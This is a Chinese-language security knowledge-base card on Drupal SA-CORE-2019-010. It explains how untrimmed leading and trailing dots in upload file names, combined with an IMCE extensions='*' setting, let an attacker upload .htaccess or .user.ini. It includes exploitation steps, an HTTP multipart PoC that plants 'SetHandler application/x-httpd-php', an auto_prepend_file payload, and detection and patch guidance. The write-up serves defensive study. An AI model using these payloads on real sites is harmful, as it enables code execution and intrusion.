---
id: web-generic-file-upload-drupal-leading-trailing-dot-htaccess-userini
title: Drupal SA-CORE-2019-010：file_save_upload 未去除文件名首尾点，配合放开扩展名的模块上传 .htaccess/.user.ini
type: scenario
domain: web
path: web/generic/file-upload
technique: drupal-leading-trailing-dot-htaccess-upload
tags:
- drupal
- php
- file-upload
- htaccess
- user-ini
- filename-bypass
- imce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: Drupal core 8.8.x-dev / 8.7.x-dev（SA-CORE-2019-010 原文标注；8.8.1 含补丁）
verification:
  verified_by: V1225
  verified_at: '2026-12-14T06:45:54+08:00'
  notes: 已对照原文全文与13张图核对：SA-CORE-2019-010 描述（8.8.x-dev/8.7.x-dev）、file_save_upload 未 trim 首尾点、8.8.1 trim 补丁、IMCE extensions=* 与前端过滤可抓包绕过、.htaccess/.user.ini 落盘及补丁后变 htaccess/user.ini 均与原文一致；affected_versions 按原文标注 8.8.x-dev/8.7.x-dev；原文未给 CVE 编号故留空；与通用 .htaccess 覆盖卡不同入口，保留独立卡成立
url: /docs/web/generic/file-upload/web-generic-file-upload-drupal-leading-trailing-dot-htaccess-userini/
draft: false
kb_aliases:
- Drupal 首尾点文件名
- SA-CORE-2019-010
- .htaccess 上传
- .user.ini 上传
- file_save_upload 点号未过滤
- IMCE 任意后缀上传
- Drupal 上传覆盖 htaccess
---

## 一句话结论

Drupal 8 核心 `file_save_upload()` 直接使用客户端原始文件名，不像 Drupal 7 那样去掉首尾的点；当站点安装了允许任意扩展名的 contributed 模块（如 IMCE 配置 `extensions="*"`）时，攻击者抓包修改 multipart 文件名即可上传 `.htaccess`/`.user.ini` 到公共 files 目录，覆盖或绕过 Drupal 默认 .htaccess 提供的保护（例如重新放开目录内 PHP 解析），为后续代码执行创造条件。

## 原理

- 核心上传函数 `_file_save_upload_single()` 用客户端文件名建实体，未做点号处理：
  ```php
  $values = [
    'uid' => $user->id(),
    'status' => 0,
    'filename' => $file_info->getClientOriginalName(),   // 保留首尾的点
    'uri' => $file_info->getRealPath(),
    'filesize' => $file_info->getSize(),
  ];
  ```
  Drupal 7 的 `file_save_upload()` 会去掉首尾点，Drupal 8 没有，这是 SA-CORE-2019-010 的根因。
- 扩展名校验由调用方传入的 `file_validate_extensions` 决定。IMCE 模块的 `opUpload()`：
  ```php
  $exts = $fm->getConf('extensions', '');
  $validators['file_validate_extensions'] = [$exts === '*' ? NULL : $exts];
  ```
  配置为 `*` 时 validator 为 NULL（不限制扩展名），服务端不拦任何后缀。
- Drupal 默认在 files 目录放置 `.htaccess` 限制 PHP 执行；攻击者上传同名 `.htaccess`（覆盖）或 `.user.ini` 即可改变该目录的 Web 服务器行为，例如 `SetHandler application/x-httpd-php`、`AddType ... .txt` 或 `auto_prepend_file`。
- IMCE 页面对 `.htaccess` 的拒绝（".htaccess is not allowed"）只是前端过滤，抓包改文件名/直接构造 multipart 请求即可绕过；真正决定能否落盘的是服务端 validator。
- 补丁（8.8.1）：`'filename' => trim($file_info->getClientOriginalName(), '.')`，首尾点被去掉，`.htaccess` 落盘为 `htaccess`、`.user.ini` 落盘为 `user.ini`，配置不再生效。

## 触发条件

- Drupal core 为 SA-CORE-2019-010 修复前版本（原文标注 8.8.x-dev / 8.7.x-dev，8.8.1 含补丁）。
- 存在允许任意扩展名的上传点：contributed 模块配置为 `extensions="*"`（如 IMCE），或其它把 `file_validate_extensions` 置空的上传点。
- 攻击者可访问该上传功能（如 IMCE `/imce/public` 管理界面；部分配置需登录）。
- Web 服务器为 Apache 且 files 目录 `AllowOverride` 允许 .htaccess 生效，或 PHP-FPM 会读取 `.user.ini`。

## 利用步骤

1. 指纹识别 Drupal 版本与已装模块；访问 IMCE 上传界面确认扩展名配置为 `*`。
2. 直接上传 `.htaccess` 会被前端提示拒绝；用 Burp 抓包修改 multipart 的 `filename` 为 `.htaccess`（或 `.user.ini`），服务端 validator 为 `*` 时放行。
3. 上传内容写成配置覆盖，例如：
   - `.htaccess`：`SetHandler application/x-httpd-php` 或 `AddType application/x-httpd-php .txt`，解除默认 .htaccess 对 PHP 的限制；
   - `.user.ini`：`auto_prepend_file=/path/to/evil` 之类的配置。
4. 文件落到 `sites/default/files/...` 后，配合后续上传的脚本文件触发解析/执行。
5. 修复后验证：8.8.1 起首尾点被 trim，上传的 `.htaccess` 落盘为 `htaccess`，不再被服务器当作配置。

## PoC

```http
POST /imce/public HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="files[imce][]"; filename=".htaccess"
Content-Type: application/octet-stream

SetHandler application/x-httpd-php
------x--
```

```text
# 上传成功后 files 目录出现 .htaccess（3 字节测试内容或上述配置）
# 修复版本上同样请求落盘为 htaccess，配置不生效
```

## 变体与关联

- 变体：`.user.ini` 走 PHP-FPM 的 per-directory 配置，作用与 .htaccess 类似（auto_prepend_file/auto_append_file）。
- 变体：任意把 `file_validate_extensions` 设为空/`*` 的 Drupal 上传点（文件字段配置、第三方模块）都可作为入口。
- 关联：[[web-generic-file-upload-ai-first-1kb-scan-padding-htaccess-webshell]]（.htaccess AddType 让 txt 被当 PHP 执行）；[[web-generic-file-upload-cookie-admin-htaccess-png-race-webshell]]（.htaccess SetHandler 解析 png）；[[web-php-framework-drupal-drush-reset-password-php-filter-module-webshell]]（同 Drupal 生态的后台到 webshell）。
- 边界：需要存在放开扩展名的上传点；原文演示到 .htaccess/.user.ini 成功落盘，未进一步演示 webshell 执行，危害以"上传系统配置文件、绕过默认 .htaccess 保护"为准。

## 检测与防御

- 修复：升级 Drupal core 到含 SA-CORE-2019-010 补丁的版本（原文对照 8.8.1）。
- 加固：上传校验始终使用显式扩展名白名单，禁止 `*`/NULL 全放行；检查 files 目录 .htaccess 内容与完整性；必要时把 `user_ini.filename` 置空禁用 .user.ini。
- 检测：上传文件名以点开头/结尾（`.htaccess`、`.user.ini`、`foo.`）；files 目录中 .htaccess 的创建/修改事件；上传接口返回文件名与请求文件名不一致的请求。
